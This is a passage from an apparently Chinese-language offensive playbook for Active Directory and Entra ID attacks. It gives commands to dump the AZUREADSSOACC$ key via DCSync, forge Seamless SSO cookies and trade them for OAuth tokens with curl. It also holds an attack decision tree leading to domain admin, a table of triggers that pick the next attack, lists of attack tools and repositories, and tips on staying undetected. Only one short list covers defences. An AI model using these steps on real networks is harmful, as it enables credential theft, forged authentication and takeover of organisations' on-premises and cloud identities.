python3 SeamlessCookie.py --aes-key <AZUREADSSOACC_AES256> `
  --domain domain.local --user administrator

# Step 3: 在浏览器中使用 Seamless SSO Cookie
# Cookie 格式:
# x-ms-RefreshTokenCredential: <seamless_sso_token>
# 设置在 example.com 域

# 使用 curl 访问 M365
curl -s -H "Cookie: x-ms-RefreshTokenCredential=<seamless_sso_token>" `
  "https://example.com/<tenant_id>/oauth2/v2.0/authorize?..."
```

```bash
# Seamless SSO → Kerberos 跳板 (完整链)

# Step 1: 提取密钥 (DCSync)
impacket-secretsdump -just-dc-user "AZUREADSSOACC$" `
  domain.local/administrator:[REDACTED-EMAIL] | grep "aes256\|aes128\|ntlm"

# Step 2: 生成 Seamless SSO Cookie
python3 azure_sso_cookie.py --ntlm <NTLM_HASH> `
  --sso-domain domain.local `
  --target-domain example.com `
  --upn [REDACTED-EMAIL] `
  --output sso_cookie.txt

# Step 3: 使用 Cookie 获取 OAuth 令牌
curl -v -s -b "x-ms-RefreshTokenCredential=$(cat sso_cookie.txt)" `
  "https://example.com/<tenant_id>/oauth2/v2.0/token" `
  -d "grant_type=refresh_token&client_id=<app_id>&scope=https://example.com/.default"
```

### 12.3 跨协议跳板: Seamless SSO → Kerberos → NTLM

```powershell
# 多协议跳板链:
# Cookie (云) → OAuth Token (M365) → Kerberos (本地) → NTLM (跨系统)

# Step 1: 从 Seamless SSO Cookie 获取 OAuth Token
# (如上)

# Step 2: 使用 OAuth Token 访问 M365 服务
# 可以访问 Exchange Online, SharePoint, Teams 数据

# Step 3: 如果 OAuth Token 有 on-premise 权限
# 使用 Token 中的 Kerberos 断言进行跳板

# Step 4: 使用 Kerberos 票据做 NTLM 中继
# 混合 Exchange 服务器的特权访问

# 重点: 不需要域用户密码
#       只需要 AZUREADSSOACC$ 的密钥
```

### 12.4 Seamless SSO 防御

```
防御措施:
  1. 定期轮换 AZUREADSSOACC$ 密码 (手动)
     Reset-AzureADSSOAccPassword.ps1
  2. 条件访问策略: 要求设备合规 + MFA
  3. 监控 AZUREADSSOACC$ 的 DCSync 操作
  4. 启用 Seamless SSO 的日志记录
  5. 对 AZUREADSSOACC$ 启用 Protected Users 组 (阻止 NTLM)
```

---

## 13. 工具链与资源

### 13.1 工具版本速查 (2026-07)

| 工具 | 版本 | 关键新增功能 |
|------|------|-------------|
| **Rubeus** | v3.2+ | Diamond /ldap PAC改进, Diamond /randomizepac, /pacoffset |
| **certipy-merged** | v5.1+ | ESC1-16支持, KDFv2, EKUwu, Schannel认证 |
| **Impacket** | v0.13.0+ | Sapphire Ticket, ntlmrelayx SOCKS改进 |
| **BloodHound CE** | v9.2.0+ | OID组链接, OpenHound, 增量边缘更新 |
| **SharpHound** | v2.13.0+ | Azure Hybrid, IWA认证, gMSA数据采集 |
| **NetExec** | v1.2+ | S4U改进, RBCD U2U模块, Schannel模块 |
| **Skewrun** | v1.0 | Kerberos时钟偏移绕过, 票据有效期延长 |
| **OverLAPS** | v1.0 | Frida Hook laps.dll, LAPS密码旁路捕获 |
| **ADSyncCertDump** | v1.0 | Entra Connect证书提取 |
| **SeamlessCookie** | v1.0 | Seamless SSO Cookie生成 |
| **gMSADumper** | latest | gMSA密码提取 |
| **Empire** | v6.6.0+ | Diamond Ticket模块, BOF AMSI/ETW绕过 |

### 13.2 攻击链决策树

```
发现域名/AD环境
├─ 有域凭据?
│  ├─ 有 → BloodHound CE枚举
│  │  ├─ gMSA可写? → BadSuccessor dMSA → DA
│  │  ├─ ADCS漏洞? → ESC13-16 → DA
│  │  ├─ ACL路径? → RBCD/ShadowCred → DA
│  │  └─ 正常凭证 → Kerberoast/DCSync → DA
│  └─ 无 → 匿名枚举
│     ├─ ASREPRoast? → 用户hash破解
│     ├─ LDAP匿名绑定? → 用户/组枚举
│     └─ SMB空会话? → 用户/共享枚举
│
├─ 有本地管理员?
│  ├─ LSASS转储 → 域凭据提取
│  ├─ OverLAPS → LAPS密码捕获
│  └─ SAM/SYSTEM → 本地hash提取
│
├─ 有Entra ID访问?
│  ├─ SyncJacking (本地AD GenericWrite) → 云身份接管
│  ├─ CVE-2025-55241 (Actor Token) → 跨租户模拟
│  ├─ Seamless SSO Key (DCSync AZUREADSSOACC$) → 云认证绕过
│  └─ Pass-the-Cert KDFv2 → 证书→TGT→DCSync
│
└─ 处在中间人位置?
   ├─ CVE-2026-20929 CNAME中继 → Kerberos票据劫持
   ├─ CVE-2026-26128 Unicode反射 → Kerberos反射中继
   ├─ SMB→WebDAV回退 → NTLM中继绕过签名
   └─ CVE-2026-24294 → SMB反射LPE → SYSTEM
```

### 13.3 关键GitHub仓库

| 仓库 | 说明 |
|------|------|
| https://github.com/ly4k/Certipy | ADCS攻击框架 |
| https://github.com/zimedev/certipy-merged | certipy增强版 (ESC1-16) |
| https://github.com/fortra/impacket | Kerberos/NTLM攻击库 |
| https://github.com/BloodHoundAD/BloodHound | AD攻击路径分析 |
| https://github.com/GhostPack/Rubeus | Kerberos票据操作 |
| https://github.com/Semperis/ADSyncCertDump | Entra Connect证书提取 |
| https://github.com/AndroidDev1/SeamlessCookie | Seamless SSO Cookie生成 |
| https://github.com/skewrun/skewrun | Kerberos时钟偏移绕过 |
| https://github.com/overlaps/overlaps | Frida Hook laps.dll |
| https://github.com/cyberark/gMSADumper | gMSA密码提取 |
| https://github.com/0xNDI/CVE-2026-24294 | NTLM反射LPE |
| https://github.com/ShutdownRepo/dcshadow | Python DCShadow |
| https://github.com/p0dalirius/Coercer | 全合一强制认证 |
| https://github.com/rootsecdev/relay_bible | NTLM中继参考大全 |
| https://github.com/Dirk-jan/AzureADHybridTools | Azure AD混合工具集 |

---

## 14. 触发信号与联动

### 14.1 自动触发信号表

| 信号 | 触发动作 | 参考章节 |
|------|---------|---------|
| 发现 gMSA 账户 | BloodHound检查gMSA ACL → BadSuccessor攻击 | 2 |
| KRBTGT AES256 密钥获得 | Diamond Ticket + /ldap 模式 | 1 |
| CA服务器发现 | Certipy find → ESC13-16检测 | 3 |
| LAPS启用环境 | OverLAPS Frida部署 | 4 |
| DNS投毒/ARP欺骗位置 | CVE-2026-20929 CNAME中继 | 5.2 |
| 时钟偏移超5分钟 | Skewrun免root绕过 | 6 |
| MAQ=0环境 | RBCD U2U绕过 | 7 |
| SMB签名强制环境 | SMB→WebDAV回退中继 | 8.1 |
| Windows Server 2025 | CVE-2026-24294 LPE | 8.2 |
| Entra Connect服务器访问 | ADSyncCertDump证书提取 | 9.2 |
| 本地AD GenericWrite | SyncJacking云身份接管 | 9.1 |
| AZUREADSSOACC$ 密钥获得 | Seamless SSO Cookie → 云访问 | 12 |
| 证书(.pfx)获得 | Pass-the-Cert KDFv2 PKINIT | 10 |
| 跨租户访客用户 | CVE-2025-55241 Actor Token 模拟 | 9.5 |
| 低权限应用令牌 | NAA Token Brokering → 高权限令牌 | 11 |
| WAM缓存发现 | BroCI Token代理攻击 | 11.3 |

### 14.2 跨文件联动

```
与其他技能文件的联动:

ad-attack-deep-2025-2026-matrix-v1.md:
  - Diamond/Sapphire Ticket 基础 → 本文 1. Diamond /ldap 增强
  - ESC1-12 基础 → 本文 3. ESC13-16 深度利用
  - NTLM中继基础 → 本文 8. SMB→WebDAV + CVE-2026-24294
  - SyncJacking基础 → 本文 9.1 SyncJacking深度
  - CVE-2025-55241基础 → 本文 9.5 Actor Token深度

cloud-exploitation-2025-2026-matrix-v1.md:
  - Entra ID攻击 → 本文 9. Entra ID深度
  - Azure AD Connect → 本文 9.2 ADSyncCertDump
  - 云凭证 → 本文 12. Seamless SSO

azure-ad-attack-skill.md:
  - Pass-the-PRT → 本文 10. Pass-the-Cert复兴
  - Golden SAML → 本文 9.2 SyncJacking云身份
  - ROADtools → 本文 13. 工具参考

post-exploitation-master.md:
  - 域控后 → 本文 2. BadSuccessor持久化
  - 持久化策略 → 本文 4. OverLAPS持久化
```

### 14.3 信号→章节快速索引

| 你想做什么 | 跳到章节 |
|-----------|---------|
| 最大化Diamond Ticket隐蔽性 | 1.2 /ldap 模式 |
| gMSA滥用提权 | 2. BadSuccessor |
| ADCS提权 (OID组) | 3.1 ESC13 |
| ADCS提权 (身份模拟) | 3.2 ESC14 |
| ADCS EKU注入 | 3.3 ESC15 |
| 监听LAPS密码 | 4. OverLAPS |
| Kerberos CNAME中继 | 5.2 CVE-2026-20929 |
| Kerberos Unicode反射 | 5.1 CVE-2026-26128 |
| 时钟偏移绕过 | 6. Skewrun |
| MAQ=0时RBCD | 7. RBCD U2U |
| SMB签名绕过 | 8.1 WebDAV回退 |
| Server 2025 LPE | 8.2 CVE-2026-24294 |
| 云身份接管 | 9.1 SyncJacking |
| Entra Connect证书 | 9.2 ADSyncCertDump |
| 跨租户攻击 | 9.5 Actor Token |
| 证书→TGT | 10. Pass-the-Cert KDFv2 |
| 应用令牌代理 | 11. NAA/BroCI |
| Cookie→Kerberos跳板 | 12. Seamless SSO |

---

> **最终提示 (2026年7月):**
> 1. Diamond Ticket + /ldap 是最隐蔽的票据伪造方法 (17%检测率)
> 2. BadSuccessor dMSA 攻击是未修补设计缺陷 — gMSA 是新的高价值目标
> 3. ADCS ESC13 (OID组链接) 和 ESC14 (altSecurityIdentities) 是最新的提权路径
> 4. OverLAPS 被动监听 LAPS 密码 — 不需要对 AD 读权限
> 5. CVE-2026-26128 和 CVE-2026-20929 使 Kerberos 中继绕过传统签名保护
> 6. SyncJacking 在未打补丁环境中仍然有效 (2026年3月后有修复)
> 7. Seamless SSO Cookie → Kerberos 跳板是云到本地的桥接攻击
> 8. RBCD U2U 绕过 MAQ=0 限制 — 不需要创建机器账户
> 9. Skewrun 不需要 root 即可绕过 Kerberos 时钟偏移限制
> 10. Pass-the-Cert KDFv2 使证书认证绕过传统限制
> 11. NAA/BroCI 令牌代理是新出现的 Entra ID 攻击面
